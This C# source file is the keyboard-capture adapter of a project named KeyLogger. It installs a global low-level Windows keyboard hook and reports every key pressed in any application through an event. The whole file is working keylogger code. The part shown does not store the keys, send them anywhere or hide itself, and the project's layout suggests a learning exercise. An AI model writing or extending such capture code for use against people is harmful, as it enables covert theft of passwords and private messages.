using KeyLogger.ports;
using System;
using System.Diagnostics;
using System.Runtime.InteropServices;
using System.Windows.Forms;

namespace KeyLogger.adapters;

internal class GlobalKeyCapturer : IKeyCapturer
{
    public event Action<Keys> KeyCaptured;

    private delegate IntPtr LowLevelKeyboardProc(
        int nCode,
        IntPtr wParam,
        IntPtr lParam
    );

    private IntPtr _hookId = IntPtr.Zero;
    private LowLevelKeyboardProc _proc;

    private const int WH_KEYBOARD_LL = 13;
    private const int WM_KEYDOWN = 0x0100;

    [DllImport("user32.dll")]
    private static extern IntPtr SetWindowsHookEx(
        int idHook,
        LowLevelKeyboardProc lpfn,
        IntPtr hMod,
        uint dwThreadId);

    [DllImport("user32.dll")]
    private static extern bool UnhookWindowsHookEx(
        IntPtr hhk);

    [DllImport("user32.dll")]
    private static extern IntPtr CallNextHookEx(
        IntPtr hhk,
        int nCode,
        IntPtr wParam,
        IntPtr lParam);

    [DllImport("kernel32.dll")]
    private static extern IntPtr GetModuleHandle(
        string lpModuleName);

    public GlobalKeyCapturer()
    {
        _proc = HookCallback;
    }
    public void StartCapturing()
    {
        _hookId = SetHook(_proc);
    }

    public void StopCapturing()
    {
        UnhookWindowsHookEx(_hookId);
    }

    private IntPtr SetHook(LowLevelKeyboardProc proc)
    {
        using Process curProcess = Process.GetCurrentProcess();
        using ProcessModule curModule = curProcess.MainModule;

        return SetWindowsHookEx(
            WH_KEYBOARD_LL,
            proc,
            GetModuleHandle(curModule.ModuleName),
            0);
    }

    private IntPtr HookCallback(int nCode, IntPtr wParam, IntPtr lParam)
    {
        if (nCode >= 0 && wParam == (IntPtr)WM_KEYDOWN)
        {
            int vkCode = Marshal.ReadInt32(lParam);

            Keys key = (Keys)vkCode;

            KeyCaptured?.Invoke(key);
        }

        return CallNextHookEx(_hookId, nCode, wParam, lParam);
    }
}

